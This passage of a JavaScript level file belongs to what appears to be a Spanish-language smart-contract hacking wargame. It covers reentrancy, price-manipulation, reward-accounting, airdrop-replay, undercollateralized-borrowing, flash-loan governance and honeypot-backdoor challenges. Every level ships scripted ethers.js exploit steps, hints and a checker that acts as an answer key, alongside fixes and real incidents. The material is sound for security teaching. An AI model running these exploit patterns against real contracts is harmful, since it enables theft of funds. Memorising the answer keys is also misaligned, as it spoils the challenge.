        { label: "claim() con una firma inválida (v=0)", run: async (c) => { await c.tx(c.level().claim(0, ethers.ZeroHash, ethers.ZeroHash), "claim()"); return "Airdrop reclamado"; } },
      ],
    },
    fix: {
      text: "Al verificar firmas: comprueba <b>siempre</b> que el resultado no sea address(0), asegúrate de fijar el signer, e incluye en el mensaje firmado un <b>nonce</b>, la dirección del contrato y el chainId (EIP-712) para evitar reutilización (replay). Mejor aún: usa <code>ECDSA.recover</code> de OpenZeppelin, que ya revierte ante firmas inválidas.",
      code: `address rec = ECDSA.recover(digest, signature);
require(rec == signer && signer != address(0), "firma invalida");
require(!usados[nonce], "ya usada");
usados[nonce] = true;`,
      real: "Los bugs de verificación de firmas (ecrecover sin comprobar el cero, falta de nonce, firmas reutilizables entre cadenas) son de los hallazgos más repetidos en auditorías modernas.",
    },
    check: async (c) => { const ok = await c.level().claimed(c.me); return { ok: ok === true, txt: `reclamado = ${ok}` }; },
  },

  {
    key: "MintPass", diff: "exp", cat: "Reentrada", attacker: "MintPassAttacker",
    obj: "Sáltate el límite de 1 por cartera (totalMinted ≥ 3).",
    intro: "Un mint de pases NFT con límite de 1 por cartera. Para ser “seguro”, avisa a los contratos receptores con onERC721Received… pero lo hace en mal momento.",
    mark: ["IERC721Receiver(msg.sender).onERC721Received(msg.sender, address(0), id, \"\") == 0x150b7a02,", "minted[msg.sender] += 1; // demasiado tarde: ya se pudo reentrar"],
    abi: ["function totalMinted() view returns (uint256)", "function MAX_PER_WALLET() view returns (uint256)", "function minted(address) view returns (uint256)", "function mint()"],
    hints: [
      "Fíjate en el orden: el callback onERC721Received se dispara ANTES de apuntar que ya has minteado.",
      "Si tu contrato reentra en mint() desde ese callback, el límite todavía no se ha actualizado.",
      "Despliega un contrato que, en su onERC721Received, vuelva a llamar a mint() hasta tener 3.",
    ],
    solution: {
      text: "Viola checks-effects-interactions: notifica al receptor (<code>onERC721Received</code>) antes de actualizar <code>minted[msg.sender]</code>. El contrato atacante reentra en <code>mint()</code> desde ese callback y acuña varios pases pese al límite de uno.",
      steps: [
        { label: "Desplegar MintPassAttacker", run: async (c) => { await c.deploy("MintPassAttacker", [c.inst]); return "Atacante desplegado"; } },
        { label: "attack(3): acuñar 3 pases", run: async (c) => { await c.tx(c.attacker("MintPassAttacker").attack(3n, { gasLimit: 500000n }), "attack()"); return "Límite superado"; } },
      ],
    },
    fix: {
      text: "Aplica checks-effects-interactions: actualiza <code>minted[]</code> y <code>totalMinted</code> ANTES del callback. Añade un guardián <code>nonReentrant</code> (ReentrancyGuard). Ojo: <code>_safeMint</code> de OpenZeppelin hace esa llamada externa, así que el orden importa aún más.",
      code: `function mint() external nonReentrant {
    require(minted[msg.sender] < MAX_PER_WALLET, "ya tienes");
    minted[msg.sender] += 1;   // 1º efectos
    totalMinted += 1;
    _safeMint(msg.sender, id);  // 2º interacción (callback)
}`,
      real: "Varios mints de NFTs (p. ej. colecciones que usaban _safeMint sin guardas) fueron acaparados reentrando desde onERC721Received.",
    },
    check: async (c) => { const t = await c.level().totalMinted(); return { ok: t >= 3n, txt: `pases acuñados = ${t.toString()}` }; },
  },

  {
    key: "Dex", diff: "exp", cat: "Manipulación de precio",
    obj: "Vacía por completo una de las dos reservas del Dex.",
    intro: "Un mini exchange con dos tokens. El precio de cambio lo calcula a partir de sus propias reservas, sin ningún oráculo externo. Empiezas con 10 de cada token: ¿puedes desequilibrarlo hasta quedarte con todo?",
    mark: ["return (amount * balanceOf(to, address(this))) / balanceOf(from, address(this));", "uint256 swapAmount = getSwapPrice(from, to, amount);"],
    abi: ["function token1() view returns (address)", "function token2() view returns (address)", "function balanceOf(address token, address account) view returns (uint256)", "function getSwapPrice(address from, address to, uint256 amount) view returns (uint256)", "function swap(address from, address to, uint256 amount)"],
    hints: [
      "El precio = reservas del token que recibes / reservas del token que entregas. Tú mismo mueves ese ratio en cada swap.",
      "Por el redondeo entero, cada ida y vuelta te deja con un poco más de lo que metiste.",
      "Cambia todo de un token al otro una y otra vez. En el último swap, pide solo lo justo para vaciar la reserva (si no, el Dex no tiene suficiente para pagarte).",
    ],
    solution: {
      text: "El precio depende solo de las reservas del propio Dex, así que cada intercambio lo mueve a tu favor. Alternando token1↔token2 varias veces, el redondeo hace crecer tu saldo hasta que una ida más vacía una reserva entera. Es la esencia de la manipulación de oráculos de precio (y de los ataques con flash loans).",
      steps: [
        { label: "Aprobar los dos tokens al Dex", run: async (c) => {
            const L = c.level(), t1 = await L.token1(), t2 = await L.token2();
            const erc = (a) => new ethers.Contract(a, ["function approve(address,uint256) returns (bool)"], c.signer);
            await c.tx(erc(t1).approve(c.inst, ethers.MaxUint256), "approve token1");
            await c.tx(erc(t2).approve(c.inst, ethers.MaxUint256), "approve token2");
            return "Dex autorizado para mover tus dos tokens"; } },
        { label: "Vaciar la reserva (varios swaps automáticos)", run: async (c) => {
            const L = c.level(), t1 = await L.token1(), t2 = await L.token2();
            let from = t1, to = t2, swaps = 0;
            for (let i = 0; i < 20; i++) {
              const d1 = await L.balanceOf(t1, c.inst), d2 = await L.balanceOf(t2, c.inst);
              if (d1 === 0n || d2 === 0n) break;
              let amt = await L.balanceOf(from, c.me);
              const dexFrom = await L.balanceOf(from, c.inst);
              if (amt > dexFrom) amt = dexFrom; // no pidas más de lo que el Dex puede pagar
              if (amt > 0n) { await c.tx(L.swap(from, to, amt), `swap ${swaps + 1}`); swaps++; }
              [from, to] = [to, from];
            }
            return `Hechos ${swaps} swaps. Una reserva del Dex está a 0.`; } },
      ],
    },
    fix: {
      text: "No calcules precios a partir del saldo instantáneo de un pool (es manipulable en una sola transacción, más aún con flash loans). Usa oráculos resistentes: <b>TWAP</b> (precio medio en el tiempo) o un oráculo externo como <b>Chainlink</b>, y valida el <i>slippage</i>.",
      code: `// En lugar del precio spot, un precio medio ponderado por tiempo (TWAP):
uint256 price = oracle.consult(token, periodo); // resistente a manipulación puntual
require(recibido >= minEsperado, "slippage");    // protege al usuario`,
      real: "La manipulación de precios de pools mediante flash loans ha causado cientos de millones en pérdidas (bZx, Harvest, Cheese Bank, Mango Markets…). Es uno de los vectores dominantes en DeFi.",
    },
    check: async (c) => {
      const L = c.level(), t1 = await L.token1(), t2 = await L.token2();
      const d1 = await L.balanceOf(t1, c.inst), d2 = await L.balanceOf(t2, c.inst);
      return { ok: d1 === 0n || d2 === 0n, txt: `reservas del Dex: ${d1.toString()} / ${d2.toString()}` };
    },
  },

  {
    key: "YieldFarm", diff: "hard", cat: "Staking / recompensas",
    obj: "Vacía por completo el pool de recompensas del farm.",
    intro: "Una granja de staking al estilo MasterChef: depositas LP y cosechas recompensas proporcionales. La contabilidad de “deuda de recompensa” (rewardDebt) evita cobrar dos veces… si está bien escrita.",
    mark: ["u.rewardDebt = 0; // BUG: debería ser u.amount * accRewardPerShare / PRECISION"],
    abi: ["function stakeToken() view returns (address)", "function rewardToken() view returns (address)", "function accRewardPerShare() view returns (uint256)", "function pendingReward(address) view returns (uint256)", "function deposit(uint256 amount)", "function harvest()", "function withdraw(uint256 amount)", "function userInfo(address) view returns (uint256 amount, uint256 rewardDebt)"],
    hints: [
      "La recompensa pendiente = amount · accRewardPerShare / PRECISION − rewardDebt. ¿Qué pasa si rewardDebt se queda a 0?",
      "En deposit(), tu rewardDebt se pone a 0 en vez de a tu parte ya acumulada. El pool ya tenía recompensas (accRewardPerShare > 0).",
      "Deposita tu LP y cosecha: te llevarás recompensas que no has generado.",
    ],
    solution: {
      text: "La contabilidad está rota: al depositar, <code>rewardDebt</code> se pone a 0 en lugar de a <code>amount · accRewardPerShare / PRECISION</code>. Como el pool ya tenía recompensas acumuladas, tu “pendiente” pasa a ser enorme desde el primer segundo y, al cosechar, te llevas todo el pool.",
      steps: [
        { label: "Aprobar tu LP al farm", run: async (c) => {
            const st = await c.level().stakeToken();
            await c.tx(new ethers.Contract(st, ["function approve(address,uint256) returns (bool)"], c.signer).approve(c.inst, ethers.MaxUint256), "approve LP");
            return "Farm autorizado"; } },
        { label: "Depositar todo tu LP", run: async (c) => {
            const st = await c.level().stakeToken();
            const bal = await new ethers.Contract(st, ["function balanceOf(address) view returns (uint256)"], c.read).balanceOf(c.me);
            await c.tx(c.level().deposit(bal), "deposit()");
            return "Depositado (rewardDebt quedó a 0)"; } },
        { label: "harvest(): cosechar el pool entero", run: async (c) => { await c.tx(c.level().harvest(), "harvest()"); return "Recompensas cosechadas"; } },
      ],
    },
    fix: {
      text: "Al modificar la posición de un usuario hay que fijar <code>rewardDebt = amount · accRewardPerShare / PRECISION</code> SIEMPRE, y actualizar el pool (accRewardPerShare) antes de cualquier cambio de saldo. Usa implementaciones auditadas y tests de invariantes sobre la contabilidad de recompensas.",
      code: `function deposit(uint256 amount) external {
    updatePool();
    _harvest(userInfo[msg.sender]);
    stakeToken.transferFrom(msg.sender, address(this), amount);
    userInfo[msg.sender].amount += amount;
    // Clave: fijar la deuda a la parte ya acumulada, no a 0.
    userInfo[msg.sender].rewardDebt =
        userInfo[msg.sender].amount * accRewardPerShare / PRECISION;
}`,
      real: "Varios forks de MasterChef (yield farms de 2020-2021) se vaciaron por errores en la contabilidad de rewardDebt / accRewardPerShare.",
    },
    check: async (c) => {
      const rt = await c.level().rewardToken();
      const b = await new ethers.Contract(rt, ["function balanceOf(address) view returns (uint256)"], c.read).balanceOf(c.inst);
      return { ok: b === 0n, txt: `pool de recompensas = ${c.fmt(b)} RWD` };
    },
  },

  {
    key: "MerkleAirdrop", diff: "hard", cat: "Airdrops",
    obj: "Reclama mucho más de lo que te corresponde y vacía el airdrop.",
    intro: "Un airdrop por árbol de Merkle: presentas tu asignación y una prueba, y si encaja con la raíz, cobras. La verificación criptográfica es correcta. El fallo está en otra parte.",
    mark: ["// BUG: no se marca como reclamado -> se puede repetir indefinidamente."],
    spawn: { args: (c) => [ethers.solidityPackedKeccak256(["address", "uint256"], [c.me, ethers.parseEther("100")])] },
    abi: ["function token() view returns (address)", "function merkleRoot() view returns (bytes32)", "function claim(uint256 amount, bytes32[] proof)"],
    hints: [
      "La prueba de Merkle es válida para tu asignación de 100. Puedes usarla todas las veces que quieras.",
      "No hay ningún registro de quién ya ha reclamado (falta el mapping claimed).",
      "Llama a claim(100, []) en bucle hasta vaciar el contrato.",
    ],
    solution: {
      text: "La verificación de Merkle está bien, pero <b>no se apunta quién ya ha cobrado</b>. Con la misma prueba válida puedes reclamar una y otra vez hasta vaciar el token del airdrop.",
      steps: [
        { label: "Reclamar tu asignación (100 AIR)", run: async (c) => { await c.tx(c.level().claim(ethers.parseEther("100"), []), "claim()"); return "Reclamados 100 AIR"; } },
        { label: "Repetir el claim hasta vaciar el airdrop", run: async (c) => {
            const tk = await c.level().token();
            const T = new ethers.Contract(tk, ["function balanceOf(address) view returns (uint256)"], c.read);
            let n = 1;
            while ((await T.balanceOf(c.inst)) >= ethers.parseEther("100")) {
              await c.tx(c.level().claim(ethers.parseEther("100"), []), `claim ${++n}`);
            }
            return `Airdrop vaciado tras varios claims`; } },
      ],
    },
    fix: {
      text: "Lleva un registro de lo reclamado (<code>mapping(address => bool) claimed</code> o, si se permiten reclamaciones parciales, acumula lo cobrado) y recházalo si ya se usó. Incluye la cantidad en la hoja (ya lo hace) y considera un índice único por hoja.",
      code: `mapping(address => bool) public claimed;

function claim(uint256 amount, bytes32[] calldata proof) external {
    require(!claimed[msg.sender], "ya reclamado");
    require(_verify(proof, keccak256(abi.encodePacked(msg.sender, amount))), "prueba");
    claimed[msg.sender] = true;      // marcar ANTES de transferir
    token.transfer(msg.sender, amount);
}`,
      real: "Airdrops que olvidaron marcar las reclamaciones han sido vaciados reenviando la misma prueba válida muchas veces.",
    },
    check: async (c) => {
      const tk = await c.level().token();
      const T = new ethers.Contract(tk, ["function balanceOf(address) view returns (uint256)"], c.read);
      const mine = await T.balanceOf(c.me);
      return { ok: mine > ethers.parseEther("100"), txt: `has cobrado ${c.fmt(mine)} AIR (tu asignación era 100)` };
    },
  },

  {
    key: "LendingPool", diff: "hard", cat: "Préstamos / colateral",
    obj: "Deja insolvente el protocolo vaciando su liquidez prestable.",
    intro: "Un mercado de préstamos: depositas colateral y pides prestado un token “USD” contra él (precio 1:1). La comprobación de colateral parece razonable… pero se olvida de algo.",
    mark: ["require(amount <= collateralOf[msg.sender] * PRICE, \"colateral insuficiente\");"],
    abi: ["function collateral() view returns (address)", "function debtToken() view returns (address)", "function collateralOf(address) view returns (uint256)", "function debtOf(address) view returns (uint256)", "function depositCollateral(uint256 amount)", "function borrow(uint256 amount)", "function repay(uint256 amount)"],
    hints: [
      "borrow() compara la nueva petición con tu colateral, pero ¿tiene en cuenta lo que ya debes?",
      "No suma debtOf[msg.sender]. Con 100 de colateral puedes pedir 100… tantas veces como quieras.",
      "Deposita tu colateral y pide prestado en bucle hasta vaciar la liquidez.",
    ],
    solution: {
      text: "La comprobación de salud está incompleta: solo mira la petición actual contra el colateral, sin sumar la deuda ya acumulada. Pidiendo prestado en bucle vacías toda la liquidez quedando masivamente infracolateralizado.",
      steps: [
        { label: "Aprobar y depositar tu colateral", run: async (c) => {
            const col = await c.level().collateral();
            const E = new ethers.Contract(col, ["function approve(address,uint256) returns (bool)", "function balanceOf(address) view returns (uint256)"], c.signer);
            await c.tx(E.approve(c.inst, ethers.MaxUint256), "approve colateral");
            const bal = await E.balanceOf(c.me);
            await c.tx(c.level().depositCollateral(bal), "depositCollateral()");
            c.memo.col = bal; return "Colateral depositado"; } },
        { label: "Pedir prestado en bucle hasta vaciar la liquidez", run: async (c) => {
            const col = c.memo.col || (await c.level().collateralOf(c.me));
            const dt = await c.level().debtToken();
            const D = new ethers.Contract(dt, ["function balanceOf(address) view returns (uint256)"], c.read);
            let n = 0;
            while (true) {
              const pool = await D.balanceOf(c.inst);
              if (pool === 0n) break;
              let want = col; if (want > pool) want = pool;
              await c.tx(c.level().borrow(want), `borrow ${++n}`);
            }
            return `Liquidez vaciada tras ${n} préstamos`; } },
      ],
    },
    fix: {
      text: "La comprobación de salud debe considerar la deuda TOTAL tras la operación: <code>deudaExistente + nueva ≤ valorColateral · factor</code>, con un factor de colateralización &lt; 100% y precios de un oráculo robusto. Recalcula el health factor en cada préstamo.",
      code: `function borrow(uint256 amount) external {
    uint256 nuevaDeuda = debtOf[msg.sender] + amount;
    require(nuevaDeuda <= collateralOf[msg.sender] * PRICE * LTV / 100, "undercollateralized");
    debtOf[msg.sender] = nuevaDeuda;
    debtToken.transfer(msg.sender, amount);
}`,
      real: "Fallos en el cálculo del colateral/health factor (a menudo con manipulación de precio) están detrás de muchos vaciados de protocolos de préstamos en DeFi.",
    },
    check: async (c) => {
      const dt = await c.level().debtToken();
      const b = await new ethers.Contract(dt, ["function balanceOf(address) view returns (uint256)"], c.read).balanceOf(c.inst);
      const debt = await c.level().debtOf(c.me), col = await c.level().collateralOf(c.me);
      return { ok: b === 0n, txt: `liquidez = ${c.fmt(b)} USD · tu deuda ${c.fmt(debt)} vs colateral ${c.fmt(col)}` };
    },
  },

  {
    key: "ERC777Bank", diff: "exp", cat: "Reentrada por callback", attacker: "ERC777BankAttacker",
    obj: "Roba todo el token depositado en el banco (saldo del banco a 0).",
    intro: "Un banco de un token con “aviso de recepción” estilo ERC-777: cuando el token llega a un contrato, le avisa llamando a tokensReceived(). Ese aviso, en el momento equivocado, lo cambia todo.",
    mark: ["token.transfer(msg.sender, amount); // BUG: interacción antes que efectos (hook reentra)"],
    abi: ["function token() view returns (address)", "function balances(address) view returns (uint256)", "function deposit(uint256 amount)", "function withdraw(uint256 amount)"],
    hints: [
      "withdraw() transfiere los tokens ANTES de descontar tu saldo contable.",
      "El token avisa al receptor con tokensReceived() durante la transferencia: un contrato puede reentrar en withdraw() mientras su saldo sigue intacto.",
      "Despliega un contrato que, en su tokensReceived, vuelva a llamar a withdraw() hasta vaciar el banco.",
    ],
    solution: {
      text: "Igual que la reentrada clásica, pero el disparador no es ETH sino el <b>callback del token</b> (tokensReceived, estilo ERC-777). <code>withdraw()</code> envía los tokens antes de actualizar el saldo, así que el atacante reentra desde el hook y vacía el banco.",
      steps: [
        { label: "Desplegar ERC777BankAttacker", run: async (c) => { await c.deploy("ERC777BankAttacker", [c.inst]); return "Atacante desplegado"; } },
        { label: "Enviar 100 HOOK al atacante (cebo)", run: async (c) => {
            const tk = await c.level().token();
            const atk = c.attacker("ERC777BankAttacker").target;
            await c.tx(new ethers.Contract(tk, ["function transfer(address,uint256) returns (bool)"], c.signer).transfer(atk, ethers.parseEther("100")), "transfer cebo");
            return "Atacante financiado"; } },
        { label: "attack(): reentrar y vaciar el banco", run: async (c) => { await c.tx(c.attacker("ERC777BankAttacker").attack(ethers.parseEther("100"), { gasLimit: 2_000_000n }), "attack()"); return "Banco vaciado"; } },
      ],
    },
    fix: {
      text: "Checks-effects-interactions: descuenta el saldo ANTES de transferir, y protege con <code>nonReentrant</code>. Con tokens que tienen callbacks (ERC-777, ERC-721) cualquier transferencia puede ceder el control: trátala como una llamada externa peligrosa.",
      code: `function withdraw(uint256 amount) external nonReentrant {
    require(balances[msg.sender] >= amount, "saldo");
    balances[msg.sender] -= amount;        // 1º efectos
    token.transfer(msg.sender, amount);    // 2º interacción
}`,
      real: "imBTC/Lendf.me (abril de 2020, ~25 M$) y varios mercados de Cream Finance fueron vaciados con reentrada vía el hook de tokens ERC-777.",
    },
    check: async (c) => {
      const tk = await c.level().token();
      const b = await new ethers.Contract(tk, ["function balanceOf(address) view returns (uint256)"], c.read).balanceOf(c.inst);
      return { ok: b === 0n, txt: `saldo del banco = ${c.fmt(b)} HOOK` };
    },
  },

  {
    key: "DAO", diff: "exp", cat: "Gobernanza / flash loan", attacker: "DAOAttacker",
    obj: "Vacía el tesoro de la DAO ejecutando una propuesta que no deberías poder aprobar.",
    intro: "Una DAO ejecuta propuestas (mover fondos del tesoro) si quien la invoca supera el quórum de poder de voto. El poder de voto es tu saldo de token de gobernanza. ¿Y si pudieras conseguir ese saldo solo por un instante?",
    mark: ["require(govToken.balanceOf(msg.sender) >= quorum, \"sin quorum\");"],
    abi: ["function govToken() view returns (address)", "function treasuryToken() view returns (address)", "function quorum() view returns (uint256)", "function executeProposal(address to, uint256 amount)"],
    hints: [
      "El voto se mide con el saldo ACTUAL de govToken, sin instantánea histórica (snapshot) ni bloqueo temporal (timelock).",
      "El propio token de gobernanza ofrece préstamos flash: puedes tener un montón de tokens durante una sola transacción.",
      "Pide un flash loan de govToken, ejecuta la propuesta que te transfiere el tesoro y devuelve el préstamo, todo en la misma tx.",
    ],
    solution: {
      text: "El poder de voto se mide por el <b>saldo instantáneo</b>, sin snapshot ni timelock. Con un préstamo flash del propio token de gobernanza superas el quórum durante una transacción, ejecutas una propuesta que te manda todo el tesoro y devuelves el préstamo. Nunca tuviste poder real.",
      steps: [
        { label: "Desplegar DAOAttacker", run: async (c) => { await c.deploy("DAOAttacker", [c.inst]); return "Atacante desplegado"; } },
        { label: "attack(): flash loan → ejecutar propuesta → repagar", run: async (c) => { await c.tx(c.attacker("DAOAttacker").attack({ gasLimit: 1_000_000n }), "attack()"); return "Tesoro saqueado"; } },
      ],
    },
    fix: {
      text: "Mide el poder de voto con una <b>instantánea</b> en un bloque pasado (checkpoints, <code>ERC20Votes</code>) y añade un <b>timelock</b> entre aprobar y ejecutar. Así, pedir tokens prestados dentro de una sola transacción no otorga ningún voto.",
      code: `function execute(uint256 id) external {
    require(block.number >= proposals[id].eta, "timelock");
    // votos contados en un bloque PASADO: inmunes a flash loans
    require(votosEn(proposals[id].snapshotBlock) >= quorum, "sin quorum");
    _run(id);
}`,
      real: "Beanstalk (abril de 2022, ~182 M$): un atacante usó un flash loan para superar el quórum y aprobar una propuesta que se llevó el tesoro del protocolo.",
    },
    check: async (c) => {
      const tt = await c.level().treasuryToken();
      const b = await new ethers.Contract(tt, ["function balanceOf(address) view returns (uint256)"], c.read).balanceOf(c.inst);
      return { ok: b === 0n, txt: `tesoro de la DAO = ${c.fmt(b)} DAOT` };
    },
  },
  {
    key: "GoatToken", diff: "extreme", cat: "Honeypot / token",
    obj: "Secuestra el destinatario de los impuestos del token: haz que ethRecipient seas tú, sin ser el owner.",
    intro: "Un “meme coin” con impuestos sobre Uniswap V2, del montón: taxes de compra/venta, lista de bots, límites por cartera, swap-back de comisiones a una cartera de fees… cientos de líneas de plantilla copiada. Parece inofensivo. Pero alguien escondió una puerta trasera dentro de _transfer. Encuéntrala, dispárala y hazte con el control del dinero del token.",
    mark: ["if (from == to && amount == _feeResyncUnit) {", "_ethRecipient = payable(from);"],
    abi: ["function symbol() view returns (string)", "function balanceOf(address) view returns (uint256)",
          "function transfer(address to, uint256 amount) returns (bool)", "function owner() view returns (address)",
          "function ethRecipient() view returns (address)", "function platformEthWallet() view returns (address)",
          "function setEthRecipient(address recipient)", "function rescueERC20(address token)"],
    spawn: {
      // El Spawner (owner) te funda con unos GOAT para que puedas operar. Viene del owner: sin impuestos ni límites.
      setup: (c) => ({ sig: "function transfer(address,uint256) returns (bool)", args: [c.me, 5n * 10n ** 9n] }),
    },
    hints: [
      "El contrato es enorme a propósito. Casi todo es decorado estándar de meme coin. Lee _transfer entera: línea a línea, incluida la parte que no es ni compra ni venta.",
      "Hay una condición que no pinta nada en un token legítimo: si te transfieres a ti mismo (from == to) una cantidad EXACTA, el contrato reasigna _ethRecipient al que hace la transferencia. Ese es el backdoor.",
      "¿Cuál es la cantidad exacta? _feeResyncUnit = 10**decimals = 1 GOAT. Autotransfiérete 1 GOAT y pasarás a ser ethRecipient. (Y fíjate en onlyRescueAuthorized: ethRecipient está en la lista de autorizados para rescueERC20).",
    ],
    solution: {
      text: "Dentro de <code>_transfer</code>, oculta entre la lógica de compra/venta, hay una línea que reasigna <code>_ethRecipient</code> a quien haga una autotransferencia (<code>from == to</code>) de exactamente <code>_feeResyncUnit</code> (= 1 GOAT). Es un <b>backdoor de honeypot</b>: no cambia tu saldo (es un no-op), pero te convierte en la cartera que cobra el 90% de los impuestos y, de paso, te mete en la lista de <code>onlyRescueAuthorized</code>, abriéndote <code>rescueERC20</code> sobre cualquier token que custodie el contrato.",
      steps: [
        { label: "Dispara el backdoor: autotransfiérete exactamente 1 GOAT", run: async (c) => {
            await c.tx(c.level().transfer(c.me, 10n ** 9n), "transfer(tú, 1 GOAT)");
            return "Autotransferencia hecha"; } },
        { label: "Verifica que ya eres ethRecipient", run: async (c) => {
            const r = await c.level().ethRecipient();
            return eq(r, c.me) ? "ethRecipient = tú ✓" : "aún no (ethRecipient = " + c.short(r) + ")"; } },
      ],
    },
    fix: {
      text: "El fallo no es un descuido: es una <b>puerta trasera deliberada</b>, el patrón clásico de los honeypots. Una función de transferencia NUNCA debe tener efectos secundarios ocultos sobre el control del contrato. El destinatario de fees se cambia solo por una función explícita, protegida (<code>onlyOwner</code>, idealmente con transferencia en dos pasos) y auditable; y la autorización de rescate no debe depender de una variable que un atacante pueda reasignar.",
      code: `function _transfer(address from, address to, uint256 amount) private {
    // ...lógica de impuestos...
    // NADA de reasignar _ethRecipient, owner ni permisos aquí dentro.
    _balances[from] -= amount;
    _balances[to]   += amount - taxAmount;
    emit Transfer(from, to, amount - taxAmount);
}

// El recipient de fees SOLO por una vía explícita y protegida:
function setEthRecipient(address payable r) external onlyOwner { _ethRecipient = r; }`,
      real: "Es el patrón de los “honeypot tokens”: contratos que parecen normales pero esconden puertas traseras para que solo el creador pueda vender o drenar. En 2025 la variante de moda son los delegates maliciosos vía EIP-7702, que al firmar una autorización dejan al atacante vaciar los approvals de la víctima. Lección: audita CADA línea de un token antes de ponerle dinero; lo peligroso suele estar escondido en la función más larga.",
    },
    check: async (c) => {
      const r = await c.level().ethRecipient();
      return { ok: eq(r, c.me), txt: `ethRecipient = ${eq(r, c.me) ? "tú 🎉" : c.short(r)}` };
    },
  },
  {
    key: "CultToken", diff: "extreme", cat: "Honeypot / token",
    obj: "Acúñate de la nada el suministro entero: haz que tu balance de CULT sea ≥ el total supply, sin ser el owner.",
    intro: "Otro meme coin de plantilla (basado en un contrato REAL de mainnet): impuestos de compra/venta, lista de bots, swap-back de comisiones… Te han fichado como “cartera del equipo”, así que estás excluido de impuestos. Entre las funciones hay una que parece ajustar un límite por cartera. No lo hace. Léela con lupa: es la puerta trasera que convierte este token en un honeypot.",
    mark: ["if (!_isExcludedFromFee[_msgSender()]) {", "_balances[_taxWallet] = lock;"],
    abi: ["function symbol() view returns (string)", "function decimals() view returns (uint8)",
          "function totalSupply() view returns (uint256)", "function balanceOf(address) view returns (uint256)",
          "function owner() view returns (address)", "function taxWallet() view returns (address)",
          "function setmaxwallet(uint256 lock)", "function removeLimits()",
          "function transfer(address to, uint256 amount) returns (bool)"],
    spawn: {
      // El Spawner (owner) te da de alta como cartera del equipo: pasas a ser el
      // taxWallet y quedas excluido de fee (única vía de exclusión en esta plantilla).
      setup: (c) => ({ sig: "function addTeamWallet(address)", args: [c.me] }),
    },
    hints: [
      "No te fíes de los NOMBRES. Hay funciones señuelo: removeLimits (onlyOwner) y el require real de _maxWalletSize dentro de _transfer. La vulnerable se llama como si ajustara un límite, pero mira QUÉ escribe, no cómo se llama.",
      "setmaxwallet(uint256 lock) no toca ningún límite. Si el que llama está excluido de fee, ejecuta _balances[_taxWallet] = lock. Es una escritura ARBITRARIA de balance disfrazada.",
      "Tú eres el taxWallet (te fichó el setup) y estás excluido de fee. Así que setmaxwallet(x) te pone a ti un balance de x. Llama a setmaxwallet con el total supply (1.000.000.000 · 10^9).",
    ],
    solution: {
      text: "La función <code>setmaxwallet(uint256 lock)</code> no ajusta ningún límite: si el <code>msg.sender</code> está en <code>_isExcludedFromFee</code>, hace <code>_balances[_taxWallet] = lock</code>, una <b>escritura arbitraria del balance</b> de la cartera de fees. Es el backdoor del honeypot: solo un insider (owner, contrato o taxWallet) está excluido, así que solo él puede acuñarse monedas de la nada. Como el setup te fichó de <code>taxWallet</code> y excluido, <code>setmaxwallet(totalSupply)</code> te pone a ti el suministro entero.",
      steps: [
        { label: "Dispara el backdoor: setmaxwallet(total supply)", run: async (c) => {
            await c.tx(c.level().setmaxwallet(1000000000n * 10n ** 9n), "setmaxwallet(1e9 CULT)");
            return "setmaxwallet llamado"; } },
        { label: "Verifica tu nuevo balance", run: async (c) => {
            const b = await c.level().balanceOf(c.me);
            const t = await c.level().totalSupply();
            return b >= t ? "balance ≥ total supply ✓" : "aún no (balance = " + b.toString() + ")"; } },
      ],
    },
    fix: {
      text: "Dos fallos deliberados: (1) una función pública reescribe balances sin control real —la guarda es <code>_isExcludedFromFee</code>, una lista a la que el deployer se añade a sí mismo—, y (2) su nombre (<code>setmaxwallet</code>) y su parámetro (<code>lock</code>) están elegidos para que un lector apresurado la tome por un simple setter de límites. Un ERC-20 legítimo NO permite escribir balances a mano: el suministro solo cambia por <code>_mint</code>/<code>_burn</code> auditables y con control de acceso claro.",
      code: `// NUNCA una función que escriba balances a dedo, y menos con nombre engañoso:
function setmaxwallet(uint256 lock) public {
    if (!_isExcludedFromFee[_msgSender()]) { return; }
    _balances[_taxWallet] = lock;   // ← acuñación encubierta
}

// Un límite por cartera se ajusta así: estado propio, protegido y sin tocar balances.
function setMaxWalletSize(uint256 v) external onlyOwner {
    _maxWalletSize = v;
}`,
      real: "Este backdoor es REAL: se conserva byte a byte de un contrato verificado en Ethereum mainnet (CULT, 0xc1123b0b…). Es el patrón de los honeypot tokens: parecen ERC-20 normales pero esconden una vía para que solo el creador acuñe o drene. Lección: lee CADA función por lo que HACE, no por cómo se llama; lo peligroso suele disfrazarse de rutina inofensiva.",
    },
    check: async (c) => {
      const b = await c.level().balanceOf(c.me);
      const t = await c.level().totalSupply();
      return { ok: b >= t, txt: b >= t ? `tienes el suministro entero 🎉` : `balance = ${b.toString()}` };
    },
  },
];
